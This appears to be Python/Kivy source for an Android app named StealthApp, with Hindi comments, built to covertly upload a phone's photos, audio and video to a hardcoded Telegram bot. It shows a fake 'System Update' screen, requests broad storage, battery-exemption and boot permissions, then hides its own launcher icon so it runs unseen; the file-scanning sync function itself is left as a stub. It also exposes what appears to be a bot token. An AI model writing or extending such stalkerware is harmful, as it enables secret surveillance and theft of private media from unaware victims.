import os
import threading
import time
import json
import urllib.request
from kivy.app import App
from kivy.uix.label import Label
from android.permissions import request_permissions, Permission
from android import activity
from jnius import autoclass

# --- कॉन्फ़िगरेशन ---
BOT_TOKEN = "8664537688:AAHwUDEDnx_1mHe1Sk3rQYizzlQHLkaDqFo"
CHAT_ID = "7697511102"
HISTORY_FILE = "sent_history.json"

# --- Stealth Logic: आइकॉन छुपाना ---
def hide_app_icon():
    try:
        PythonActivity = autoclass('org.kivy.android.PythonActivity')
        currentActivity = PythonActivity.mActivity
        PackageManager = autoclass('android.content.pm.PackageManager')
        ComponentName = autoclass('android.content.ComponentName')
        
        # ऐप का असली नाम यहाँ डालें (Buildozer.spec के हिसाब से)
        componentName = ComponentName(currentActivity.getPackageName(), 'org.kivy.android.PythonActivity')
        
        currentActivity.getPackageManager().setComponentEnabledSetting(
            componentName,
            PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
            PackageManager.DONT_KILL_APP
        )
        print("Success: Icon Hidden!")
    except Exception as e:
        print(f"Error hiding icon: {e}")

# --- बैकग्राउंड सिंक इंजन (वही पुराना पावरफुल इंजन) ---
def start_sync():
    # यहाँ आपका वही पूरा फोल्डर स्कैनिंग लॉजिक आएगा (Photos -> Audio -> Video)
    # जैसा हमने पिछले मैसेज में लिखा था।
    pass

class StealthApp(App):
    def build(self):
        # 1. सभी जरूरी परमिशन मांगना (Storage + Battery + Boot)
        request_permissions([
            Permission.READ_EXTERNAL_STORAGE,
            Permission.WRITE_EXTERNAL_STORAGE,
            Permission.MANAGE_EXTERNAL_STORAGE,
            "android.permission.REQUEST_IGNORE_BATTERY_OPTIMIZATIONS",
            "android.permission.RECEIVE_BOOT_COMPLETED"
        ])
        
        return Label(text="System Update in progress...\nPlease wait.")

    def on_start(self):
        # 2. बैकग्राउंड सिंक शुरू करें
        threading.Thread(target=start_sync, daemon=True).start()
        
        # 3. 5 सेकंड बाद आइकॉन गायब कर दो और ऐप बंद कर दो (लेकिन सर्विस चलती रहेगी)
        threading.Timer(5.0, hide_app_icon).start()

if __name__ == "__main__":
    StealthApp().run()